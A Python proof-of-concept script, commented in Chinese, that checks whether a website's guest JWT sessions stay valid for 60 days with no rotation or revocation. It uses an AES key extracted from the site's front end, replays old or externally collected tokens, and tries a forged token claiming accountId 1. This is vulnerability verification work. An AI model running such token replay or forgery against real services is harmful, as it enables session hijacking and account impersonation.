#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
验证「游客 JWT 会话不可撤销 / 无轮换 / 超长有效期」
  接口: POST /api/v2/auth/login/guest   (签发)
        POST /p/api/v1/user/info        (身份回显，仅作判据)
  症结: 纯无状态 JWT，exp = now+60d，sessionSeq 恒 0，无 logout/revoke；
        同一 deviceId 重登原样回吐同一 token。

前置: x-yes-2 协议 —— body = base64(AES-128-ECB(JSON))，
      Content-Type: application/x-yes-2，JSON 必含 time(ms)/deviceId/siteId，
      令牌走 sessionId 请求头。AES key 硬编码在前端 bundle，换站需重取。

用法:
  python guest_jwt_no_revoke.py --base https://API_HOST --site-id 420022
  python guest_jwt_no_revoke.py --base https://API_HOST --site-id 420022 --token </path/或字面旧token>

判据:
  - info -> code 0 + 回显 nickName  ⇒ 令牌有效
  - 旧 token 仍 code 0              ⇒ 过期/撤销机制缺失
  - 两次重登的 token 字节相同        ⇒ 无轮换
  - payload 仅 exp/accountId/sessionSeq 且 sessionSeq=0、exp-now≈5184000 ⇒ 结构缺陷
注意: 1040000 = 协议/字段不对（不是漏洞不成立）；1040100 = 验签/无权限。
"""
import argparse, base64, json, secrets, sys, time
import requests
from Crypto.Cipher import AES

KEY = b"RZM15kr$Oh=IxG#o"   # AES-128-ECB，前端硬编码；换站重新从前端 bundle 取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


def _pad(b): 
    n = BLOCK - len(b) % BLOCK
    return b + bytes([n]) * n


def _unpad(b):
    return b[:-b[-1]]


def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(_pad(raw))).decode()


def dec(b64):
    return json.loads(_unpad(AES.new(KEY, AES.MODE_ECB).decrypt(base64.b64decode(b64))).decode())


def dec_maybe(v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return dec(v)
        except Exception:
            return v
    return v


def sess(base, device_id):
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "Origin": base.rstrip("/"),
        "Referer": base.rstrip("/") + "/",
    })
    return s


def guest_login(s, base, site_id, device_id, token=None):
    """带 token 再登录 = 复登；返回服务端回吐的 token"""
    h = {"sessionId": token} if token else {}
    body = enc({"siteId": site_id, "deviceId": device_id,
                "time": int(time.time() * 1000), "official_type": 1})
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest", data=body, headers=h, timeout=20)
    print(f"[login] HTTP {r.status_code} {r.text[:200]}")
    j = r.json()
    d = dec_maybe(j.get("data"))
    if isinstance(d, dict):
        return d.get("sessionId") or d.get("session_id")
    return None


def info(s, base, site_id, device_id, token):
    body = enc({"time": int(time.time() * 1000), "deviceId": device_id, "siteId": site_id})
    r = s.post(base.rstrip("/") + "/p/api/v1/user/info", data=body,
               headers={"sessionId": token}, timeout=20)
    j = r.json()
    d = dec_maybe(j.get("data"))
    d = d if isinstance(d, dict) else {}
    print(f"[info] code={j.get('code')} msg={j.get('msg')} "
          f"accountId={d.get('id')} nickName={d.get('nickName')}")
    return j, d


def decode_payload(tok):
    try:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception:
        return {}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--site-id", type=int, required=True)
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    ap.add_argument("--token", help="外部采集的旧 token（字面量或文件路径）")
    a = ap.parse_args()

    s = sess(a.base, a.device_id)
    old = None
    if a.token:
        try:
            old = open(a.token).read().strip()
        except OSError:
            old = a.token.strip()
    if not old:
        old = guest_login(s, a.base, a.site_id, a.device_id)
        if not old:
            sys.exit("[!] 没拿到 sessionId：查 body 加密/字段/siteId/协议头")
        print(f"payload = {decode_payload(old)}")

    # 1) 旧 token 重放
    j0, d0 = info(s, a.base, a.site_id, a.device_id, old)
    if j0.get("code") != 0:
        sys.exit("[!] 旧 token 不可用，无法证明复用")

    p = decode_payload(old)
    exp = p.get("exp", 0)
    print(f"[age] exp-now = {exp - int(time.time())}s "
          f"(≈{round((exp - time.time()) / 86400, 2)} 天) sessionSeq={p.get('sessionSeq')}")

    # 2) 同一 deviceId 重登两次，比对是否轮换
    b = guest_login(s, a.base, a.site_id, a.device_id, old)
    c = guest_login(s, a.base, a.site_id, a.device_id, b or old)
    print(f"[rotate] B==C? {b == c}")
    jb, _ = info(s, a.base, a.site_id, a.device_id, b)
    print(f"[revoke] 重登后旧 token B 仍可用? {jb.get('code') == 0}  (无 logout 接口，只能本地删)")

    # 3) 负向对照：改 payload 不重签
    hdr, pay, sig = old.split(".")
    forged_pay = base64.urlsafe_b64encode(
        json.dumps({**p, "accountId": 1}, separators=(",", ":")).encode()).decode().rstrip("=")
    jf, _ = info(s, a.base, a.site_id, a.device_id, f"{hdr}.{forged_pay}.{sig}")
    print(f"[forged-accountId] code={jf.get('code')}（1040100 = 验签生效；1040000 = 协议错）")


if __name__ == "__main__":
    main()